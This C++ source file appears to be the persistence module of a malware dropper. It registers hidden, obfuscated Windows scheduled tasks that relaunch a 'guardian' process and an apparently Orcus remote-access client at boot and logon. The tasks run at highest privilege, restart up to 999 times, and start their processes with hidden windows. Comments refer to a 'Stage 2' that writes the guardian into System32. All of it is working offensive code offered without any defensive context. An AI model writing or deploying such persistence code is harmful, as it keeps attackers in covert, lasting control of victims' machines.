#include "rbh_shared.h"

// persistence.cpp — scheduled task for the guardian.
// Hidden, boot + logon, restart 999x/1min, highest run level with LUA fallback.
// Action path = the exact guardian path Stage 2 writes to System32.

namespace {

}  // namespace

HANDLE CreateReadyEvent() {
    WCHAR globalPrefix[128] = {0};
    WCHAR localPrefix[128] = {0};
    WCHAR name[192] = {0};
    StreamDecodeWide(kReadyGlobalPrefix, sizeof(kReadyGlobalPrefix), globalPrefix, 128);
    StreamDecodeWide(kReadyLocalPrefix, sizeof(kReadyLocalPrefix), localPrefix, 128);

    swprintf_s(name, 192, L"%s%s", globalPrefix, g_cfg.volumeSerial);
    HANDLE handle = CreateEventW(NULL, TRUE, FALSE, name);
    if (!handle) {
        swprintf_s(name, 192, L"%s%s", localPrefix, g_cfg.volumeSerial);
        handle = CreateEventW(NULL, TRUE, FALSE, name);
    }
    return handle;
}

bool LaunchGuardian(const WCHAR* guardianPath, HANDLE* readyEvent) {
    if (!guardianPath || !guardianPath[0]) return false;

    HANDLE ready = readyEvent ? *readyEvent : NULL;
    if (!ready) {
        ready = CreateReadyEvent();
        if (readyEvent) *readyEvent = ready;
    }
    WCHAR commandLine[MAX_PATH_LEN + 32] = {0};
    if (swprintf_s(commandLine, MAX_PATH_LEN + 32, L"\"%s\"", guardianPath) <= 0) {
        return false;
    }

    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(NULL, commandLine, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP,
                        NULL, NULL, &startup, &process)) {
        return false;
    }

    SafeCloseHandle(process.hThread);
    SafeCloseHandle(process.hProcess);

    // Brief wait so first run doesn't race the task registration.
    if (ready) {
        WaitForSingleObject(ready, READY_WAIT_MS);
        ResetEvent(ready);
    }
    return true;
}

bool CreateGuardianTask(const WCHAR* guardianPath) {
    if (!guardianPath || !guardianPath[0]) return false;

    WCHAR taskName[64] = {0};
    WCHAR oldTaskName[64] = {0};
    WCHAR author[128] = {0};
    WCHAR description[128] = {0};
    StreamDecodeWide(kTaskName, sizeof(kTaskName), taskName, 64);
    StreamDecodeWide(kOldTaskName, sizeof(kOldTaskName), oldTaskName, 64);
    StreamDecodeWide(kTaskAuthor, sizeof(kTaskAuthor), author, 128);
    StreamDecodeWide(kTaskDescription, sizeof(kTaskDescription), description, 128);

    HRESULT hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr)) return false;

    bool success = false;
    ITaskService* service = NULL;
    ITaskFolder* root = NULL;
    ITaskDefinition* task = NULL;
    IRegisteredTask* registered = NULL;

    do {
        if (FAILED(CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER,
                                    IID_ITaskService, reinterpret_cast<void**>(&service))) ||
            !service) break;
        if (FAILED(service->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t()))) break;
        if (FAILED(service->GetFolder(_bstr_t(L"\\"), &root)) || !root) break;

        // TASK_CREATE_OR_UPDATE preserves an existing task's security descriptor.
        // Delete first so a previously hidden/ACL'd task is recreated clean.
        hr = root->DeleteTask(_bstr_t(oldTaskName), VARIANT_FALSE);
        if (FAILED(hr) && hr != HRESULT_FROM_WIN32(ERROR_FILE_NOT_FOUND)) break;
        hr = root->DeleteTask(_bstr_t(taskName), VARIANT_FALSE);
        if (FAILED(hr) && hr != HRESULT_FROM_WIN32(ERROR_FILE_NOT_FOUND)) break;
        if (FAILED(service->NewTask(0, &task)) || !task) break;

        IRegistrationInfo* info = NULL;
        if (FAILED(task->get_RegistrationInfo(&info)) || !info) break;
        info->put_Author(_bstr_t(author));
        info->put_Description(_bstr_t(description));
        info->Release();

        IPrincipal* principal = NULL;
        if (FAILED(task->get_Principal(&principal)) || !principal) break;
        principal->put_LogonType(TASK_LOGON_INTERACTIVE_TOKEN);
        principal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);
        principal->Release();

        ITriggerCollection* triggers = NULL;
        if (FAILED(task->get_Triggers(&triggers)) || !triggers) break;
        ITrigger* trigger = NULL;
        if (FAILED(triggers->Create(TASK_TRIGGER_LOGON, &trigger)) || !trigger) break;
        ILogonTrigger* logonTrigger = NULL;
        if (FAILED(trigger->QueryInterface(IID_ILogonTrigger,
                                           reinterpret_cast<void**>(&logonTrigger))) ||
            !logonTrigger) {
            trigger->Release();
            triggers->Release();
            break;
        }
        logonTrigger->put_Enabled(VARIANT_TRUE);
        logonTrigger->Release();
        trigger->Release();

        ITrigger* bootTrigger = NULL;
        if (SUCCEEDED(triggers->Create(TASK_TRIGGER_BOOT, &bootTrigger)) && bootTrigger) {
            IBootTrigger* boot = NULL;
            if (SUCCEEDED(bootTrigger->QueryInterface(IID_IBootTrigger,
                                                      reinterpret_cast<void**>(&boot))) && boot) {
                boot->put_Enabled(VARIANT_TRUE);
                boot->Release();
            }
            bootTrigger->Release();
        }
        triggers->Release();

        IActionCollection* actions = NULL;
        if (FAILED(task->get_Actions(&actions)) || !actions) break;
        IAction* action = NULL;
        if (FAILED(actions->Create(TASK_ACTION_EXEC, &action)) || !action) {
            actions->Release();
            break;
        }
        IExecAction* execAction = NULL;
        if (FAILED(action->QueryInterface(IID_IExecAction,
                                          reinterpret_cast<void**>(&execAction))) ||
            !execAction) {
            action->Release();
            actions->Release();
            break;
        }
        // No worker arg — the guardian takes no command line.
        execAction->put_Path(_bstr_t(guardianPath));
        execAction->put_Arguments(_bstr_t(L""));
        execAction->Release();
        action->Release();
        actions->Release();

        ITaskSettings* settings = NULL;
        if (FAILED(task->get_Settings(&settings)) || !settings) break;
        settings->put_AllowDemandStart(VARIANT_TRUE);
        settings->put_StartWhenAvailable(VARIANT_TRUE);
        settings->put_Hidden(VARIANT_TRUE);
        settings->put_RunOnlyIfNetworkAvailable(VARIANT_FALSE);
        settings->put_DisallowStartIfOnBatteries(VARIANT_FALSE);
        settings->put_StopIfGoingOnBatteries(VARIANT_FALSE);
        settings->put_ExecutionTimeLimit(_bstr_t(L"PT0S"));
        settings->put_MultipleInstances(TASK_INSTANCES_IGNORE_NEW);
        settings->put_RestartInterval(_bstr_t(L"PT1M"));
        settings->put_RestartCount(999);
        settings->Release();

        auto registerTask = [&]() -> HRESULT {
            return root->RegisterTaskDefinition(_bstr_t(taskName), task,
                                                TASK_CREATE_OR_UPDATE, _variant_t(), _variant_t(),
                                                TASK_LOGON_INTERACTIVE_TOKEN, _variant_t(L""),
                                                &registered);
        };

        hr = registerTask();
        if (FAILED(hr)) {
            if (registered) {
                registered->Release();
                registered = NULL;
            }
            IPrincipal* fallbackPrincipal = NULL;
            if (SUCCEEDED(task->get_Principal(&fallbackPrincipal)) && fallbackPrincipal) {
                fallbackPrincipal->put_RunLevel(TASK_RUNLEVEL_LUA);
                fallbackPrincipal->Release();
                hr = registerTask();
            }
        }
        success = SUCCEEDED(hr);
    } while (false);

    if (registered) registered->Release();
    if (task) task->Release();
    if (root) root->Release();
    if (service) service->Release();
    CoUninitialize();
    return success;
}


// Starts the Orcus client once, hidden, right after its task is registered -
// the task covers logon, this covers the current session.
bool LaunchOrcusClient(const WCHAR* clientPath) {
    if (!clientPath || !clientPath[0]) return false;

    WCHAR commandLine[MAX_PATH_LEN + 32] = {0};
    if (swprintf_s(commandLine, MAX_PATH_LEN + 32, L"\"%s\"", clientPath) <= 0) {
        return false;
    }

    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(NULL, commandLine, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP,
                        NULL, NULL, &startup, &process)) {
        return false;
    }
    SafeCloseHandle(process.hThread);
    SafeCloseHandle(process.hProcess);
    return true;
}

// Logon task for the Orcus client. Deliberately plain: one logon trigger,
// hidden, highest run level with the same LUA fallback as the guardian task.
bool CreateOrcusTask(const WCHAR* clientPath) {
    if (!clientPath || !clientPath[0]) return false;

    WCHAR taskName[64] = {0};
    StreamDecodeWide(kOrcusTaskName, sizeof(kOrcusTaskName), taskName, 64);
    if (!taskName[0]) return false;

    HRESULT hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr)) return false;

    bool success = false;
    ITaskService* service = NULL;
    ITaskFolder* root = NULL;
    ITaskDefinition* task = NULL;
    IRegisteredTask* registered = NULL;

    do {
        if (FAILED(CoCreateInstance(CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER,
                                    IID_ITaskService, reinterpret_cast<void**>(&service))) ||
            !service) break;
        if (FAILED(service->Connect(_variant_t(), _variant_t(), _variant_t(), _variant_t()))) break;
        if (FAILED(service->GetFolder(_bstr_t(L"\\"), &root)) || !root) break;
        if (FAILED(service->NewTask(0, &task)) || !task) break;

        IPrincipal* principal = NULL;
        if (FAILED(task->get_Principal(&principal)) || !principal) break;
        principal->put_LogonType(TASK_LOGON_INTERACTIVE_TOKEN);
        principal->put_RunLevel(TASK_RUNLEVEL_HIGHEST);
        principal->Release();

        ITriggerCollection* triggers = NULL;
        if (FAILED(task->get_Triggers(&triggers)) || !triggers) break;
        ITrigger* trigger = NULL;
        if (FAILED(triggers->Create(TASK_TRIGGER_LOGON, &trigger)) || !trigger) {
            triggers->Release();
            break;
        }
        ILogonTrigger* logonTrigger = NULL;
        if (SUCCEEDED(trigger->QueryInterface(IID_ILogonTrigger,
                                             reinterpret_cast<void**>(&logonTrigger))) &&
            logonTrigger) {
            logonTrigger->put_Enabled(VARIANT_TRUE);
            logonTrigger->Release();
        }
        trigger->Release();
        triggers->Release();

        IActionCollection* actions = NULL;
        if (FAILED(task->get_Actions(&actions)) || !actions) break;
        IAction* action = NULL;
        if (FAILED(actions->Create(TASK_ACTION_EXEC, &action)) || !action) {
            actions->Release();
            break;
        }
        IExecAction* execAction = NULL;
        if (FAILED(action->QueryInterface(IID_IExecAction,
                                          reinterpret_cast<void**>(&execAction))) ||
            !execAction) {
            action->Release();
            actions->Release();
            break;
        }
        execAction->put_Path(_bstr_t(clientPath));
        execAction->put_Arguments(_bstr_t(L""));
        execAction->Release();
        action->Release();
        actions->Release();

        ITaskSettings* settings = NULL;
        if (FAILED(task->get_Settings(&settings)) || !settings) break;
        settings->put_StartWhenAvailable(VARIANT_TRUE);
        settings->put_Hidden(VARIANT_TRUE);
        settings->put_DisallowStartIfOnBatteries(VARIANT_FALSE);
        settings->put_StopIfGoingOnBatteries(VARIANT_FALSE);
        settings->put_ExecutionTimeLimit(_bstr_t(L"PT0S"));
        settings->put_MultipleInstances(TASK_INSTANCES_IGNORE_NEW);
        settings->put_RestartInterval(_bstr_t(L"PT1M"));
        settings->put_RestartCount(3);
        settings->Release();

        auto registerTask = [&]() -> HRESULT {
            return root->RegisterTaskDefinition(_bstr_t(taskName), task,
                                               TASK_CREATE_OR_UPDATE, _variant_t(), _variant_t(),
                                               TASK_LOGON_INTERACTIVE_TOKEN, _variant_t(L""),
                                               &registered);
        };

        hr = registerTask();
        if (FAILED(hr)) {
            if (registered) {
                registered->Release();
                registered = NULL;
            }
            IPrincipal* fallbackPrincipal = NULL;
            if (SUCCEEDED(task->get_Principal(&fallbackPrincipal)) && fallbackPrincipal) {
                fallbackPrincipal->put_RunLevel(TASK_RUNLEVEL_LUA);
                fallbackPrincipal->Release();
                hr = registerTask();
            }
        }
        success = SUCCEEDED(hr);
    } while (false);

    if (registered) registered->Release();
    if (task) task->Release();
    if (root) root->Release();
    if (service) service->Release();
    CoUninitialize();
    return success;
}
